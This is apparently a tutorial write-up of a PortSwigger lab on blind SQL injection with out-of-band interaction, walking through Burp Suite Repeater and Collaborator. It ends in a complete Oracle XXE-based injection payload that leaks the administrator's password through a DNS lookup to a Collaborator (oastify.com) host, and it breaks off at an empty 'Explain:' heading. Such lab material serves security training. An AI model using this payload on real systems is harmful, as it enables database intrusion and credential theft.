Hello 


Today we are going to continuing about technique in previous lab of blind SQL injection.  in this lab We will pull the data from the database.



Blind SQL injection with out-of-band interaction is a technique used when the application is not returning the results of the injected SQL query in the application's response. It involves triggering an out-of-band interaction, such as a DNS or HTTP request, to exfiltrate data from the database.

This technique can be used when the application is blind to the injected SQL. In this scenario, the application may not return any errors or data in response to a SQL injection attempt.

Blind SQL injection with out-of-band interaction can be useful in scenarios where traditional SQL injection techniques are not effective, and can be used to retrieve sensitive information, such as usernames, passwords, or other secrets from the database. ok now let's start.



****



preparing the lab




open cheat-cheat https://portswigger.net/web-security/sql-injection/cheat-sheet 

this cheat-cheat collectively contain the most of queries of SQL injection. and we can use it in real life testing. 






- in real life testing We will check for every parameter we meet during the test. port swigger facilitate process and detect tracking id to be vulenrable 
send request to repeater:





![1](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/248e33ac-9d34-4cf6-a88f-003e35a40b59)




now start testing:




****



- When do we use this technique?

Blind Out-of-band SQL Injection vulnerabilities are used when the vulnerable web application does not return the result of a query or the application returns the same result for both True and False conditions. an attacker can use out-of-band channels, such as DNS or HTTP requests, to exfiltrate sensitive data. This technique is useful when traditional in-band techniques like Boolean-based or Time-based SQL injection are not possible due to restrictions on the target web application.




****






open cheat-cheat and go to DNS lookup with data exfiltration then choose oracle. 


![2](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/6bb85ef3-9208-4d3a-af4b-de0cf58d27f6)


we will edit on this query. move it to notepad





****




the next this of editing is burp collaborator this act as external server and attacker can control it. it happen by add query and inside query add collaborator link and response of server will send to collaborator log. it has sensitive information such as password of username. 


now go to burp collaborator :


![3](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/653ed7d0-9d25-4be6-8061-9aff0ea2f0c6)




and press on copy to clipboard. you will get the link collaborator link. add that link to notepad beside the query of sql.




****




now it's time for editing the query to get the password of administrator user. query will be as following:




'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.39at9e2to3g09g5xrjqlc6furlxhld92.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--


- Explain: 

